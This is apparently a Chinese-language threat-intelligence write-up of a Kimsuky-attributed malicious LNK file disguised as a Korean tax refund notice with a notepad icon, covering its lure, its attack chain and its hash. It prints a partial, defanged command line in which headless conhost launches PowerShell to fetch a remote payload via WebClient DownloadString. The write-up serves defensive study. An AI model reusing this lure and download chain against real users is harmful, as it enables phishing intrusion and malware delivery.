# [sample] 2026-11 朝鲜 Kimsuky 同源退税主题 LNK 样本（记事本图标伪装与静默执行）

* **攻击类型**：APT 鱼叉钓鱼与恶意快捷方式投递（Windows LNK 记事本图标伪装 + 无头控制台脚本执行）
* **活跃时间与地区**：2026-11-29（首次捕获） · 韩国语境（韩文国税退税通知主题） · 单包本地实证样本（体积 `7,901` 字节）
* **涉事软件与样本**：伪装文件 `국세환급금지급통지서.lnk` · 伪装图标 `Windows\System32\notepad.exe` · 恶意家族 `Kimsuky-LNK`（`Kimsuky`） · 调用组件 `C:\WINDOWS\System32\conhost[.]exe`、`cmd`、`powershell` · 远程拉取前缀 `hxxp://ivdr…` · SHA-256：`fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Kimsuky-LNK_fb0be85cb7a4_fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Kimsuky-LNK_fb0be85cb7a4779b.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（韩文退税主题投递与记事本图标伪装）

* **行为序列与强迫交互**：
  1. 攻击者以韩文国税退税通知主题命名投递 `7,901` 字节的恶意快捷方式 `국세환급금지급통지서.lnk`。
  2. 样本在 ShellLink 图标字段中显式指向 `Windows\System32\notepad.exe`，利用 Windows 默认隐藏 `.lnk` 扩展名的机制伪装为普通文本文档，降低目标用户的点击警觉。
* **真实诱骗原话 / 界面文案**：

> **【诱饵文件名文案】**
> * `"국세환급금지급통지서.lnk"`（中文直译：“国税退还金支付通知书.lnk”）

#### 阶段 2：诱导打开与无头控制台静默启动

* **行为序列与强迫交互**：
  1. 受害者误以为是纯文本通知文档并双击打开快捷方式。
  2. ShellLink 目标直接调用 `C:\WINDOWS\System32\conhost[.]exe` 并附带 `--headless` 参数，以无窗口方式启动 `cmd /c powershell`，抑制控制台黑框闪现。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：多层十六进制解码与远程载荷拉取

* **行为序列与强迫交互**：
  1. 传入的 PowerShell 命令行携带超长十六进制编码字符串（变量 `$nbmvcbdgreh`）并执行逐层解码。
  2. 解码后通过 `System.Net.WebClient` 发起远程文本载荷拉取请求（可见目标前缀 `hxxp://ivdr…`，最终远端载荷未在本地静态样本中完整留存）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **ShellLink 结构与图标伪装**：本地静态字节解析确认样本大小为 `7,901` 字节，ShellLink 目标指向 `C:\WINDOWS\System32\conhost[.]exe`，图标字段指向 `...\Windows\System32\notepad[.]exe`。
* **无头参数与远程下载特征**：参数包含 `--headless cmd /c powershell -command $nbmvcbdgreh='244a4e53…'`，对其十六进制内容逐层还原后可见 `(New-Object System.Net.WebClient).DownloadString('hxxp://ivdr…')` 下载调用模式。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇为本地独立捕获实样静态归档，无外部网页报告链接）。
* **真实下载样本**：
  * MalwareBazaar 样本归档：https://bazaar.abuse.ch/sample/fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397/
  * SHA-256：`fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Kimsuky-LNK_fb0be85cb7a4_fb0be85cb7a4779b8cadbf8f826848895cf0475e8af5d1481695350eb9b52397.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Kimsuky-LNK_fb0be85cb7a4779b.lnk`
